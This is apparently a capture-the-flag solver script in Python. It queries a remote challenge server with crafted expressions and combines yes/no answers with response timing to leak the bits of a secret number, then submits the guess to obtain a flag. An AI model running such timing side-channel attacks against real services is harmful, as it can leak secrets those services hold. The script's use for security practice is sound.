#!/usr/bin/env python3
"""
Dual-channel solver: Use Yes/No for binary search + timing for bit extraction.

Key insight: Using '*' operator doesn't short-circuit, so both sides are evaluated.
- Yes/No answer gives us binary search info (upper 50 bits)
- Timing gives us individual bit info (any 50 bits we choose)

Query structure:
(x >= mid) * (2 ** ((bit_i of x) * SCALE))

- If x >= mid: returns 2^(...) which is truthy -> Yes!
- If x < mid: returns 0 -> No!
- Timing: fast if bit_i=0, slow if bit_i=1
"""

from pwn import *
import time

context.log_level = 'warning'

def make_op(op, arg1, arg2=None):
    if arg2 is None:
        return {'op': op, 'arg1': arg1}
    return {'op': op, 'arg1': arg1, 'arg2': arg2}

def make_bit_extract(bit_position):
    """Extract bit at position: (x // 2^bit) % 2"""
    if bit_position == 0:
        return make_op('%', 'x', 2)
    return make_op('%', make_op('/', 'x', 2**bit_position), 2)

def make_dual_query(mid, bit_position, scale=10000000):
    """
    Query that gives both:
    - Yes/No for binary search (x >= mid)
    - Timing for bit extraction (bit at bit_position)
    """
    comparison = make_op('>=', 'x', mid)
    bit_value = make_bit_extract(bit_position)
    timing_expr = make_op('**', 2, make_op('*', bit_value, scale))
    return make_op('*', comparison, timing_expr)

def send_query(io, expr):
    io.recvuntil(b'): ')
    start = time.time()
    io.sendline(repr(expr).encode())
    response = io.recvline().decode().strip()
    elapsed = time.time() - start
    return response == "Yes!", elapsed

def main():
    io = remote('35.231.13.90', 5000)

    # Binary search bounds
    low = 0
    high = 2**100

    # We'll extract bits 50-99 via binary search (upper 50 bits)
    # And bits 0-49 via timing (lower 50 bits)

    lower_bits = [None] * 50  # Bits 0-49 from timing
    timing_threshold = 0.5  # If response > 0.5s, bit is 1

    print("[*] Running 50 dual queries...")

    for i in range(50):
        mid = (low + high) // 2
        bit_to_check = i  # Check bit i via timing

        expr = make_dual_query(mid, bit_to_check, scale=10000000)
        is_yes, elapsed = send_query(io, expr)

        # Binary search update (upper bits)
        if is_yes:
            low = mid
        else:
            high = mid

        # Timing-based bit extraction (lower bits)
        lower_bits[bit_to_check] = 1 if elapsed > timing_threshold else 0

        print(f"[{i+1}/50] mid={mid:.2e}, is_yes={is_yes}, time={elapsed:.3f}s, bit[{bit_to_check}]={lower_bits[bit_to_check]}")

    # Reconstruct x
    # Upper bits from binary search: x is in range [low, high)
    # Lower 50 bits from timing

    lower_value = sum(bit * (2**i) for i, bit in enumerate(lower_bits))
    upper_base = low  # This is the lower bound from binary search

    # The final x = upper_base + (lower_value - (upper_base % 2**50))
    # But we need to be more careful...

    # Actually, let's think about this differently:
    # Binary search gave us x in [low, high) where high - low = 2^50
    # The upper bits (bits 50-99) are determined by low
    # The lower bits (bits 0-49) are from timing

    upper_bits = (low >> 50) << 50  # Clear lower 50 bits
    guess = upper_bits | lower_value

    # But wait, this might be off if the binary search boundary isn't aligned
    # Let's check if guess is in [low, high)
    if not (low <= guess < high):
        # Try alternative: use the upper bits from (low + high) // 2
        mid_upper = ((low + high) // 2 >> 50) << 50
        guess = mid_upper | lower_value
        print(f"[*] Adjusted guess using mid_upper")

    print(f"\n[*] Binary search range: [{low}, {high})")
    print(f"[*] Lower 50 bits (timing): {lower_value}")
    print(f"[*] Final guess: {guess}")

    io.recvuntil(b'Guess the number: ')
    io.sendline(str(guess).encode())

    result = io.recvline().decode()
    print(f"[*] Result: {result}")

    if "flag" in result.lower() or "Yay" in result:
        flag_line = io.recvline().decode()
        print(f"[+] Flag: {flag_line}")
    else:
        # If wrong, maybe we need to try nearby values
        print("[!] Wrong guess. Timing might have been noisy.")

    io.close()

if __name__ == "__main__":
    main()
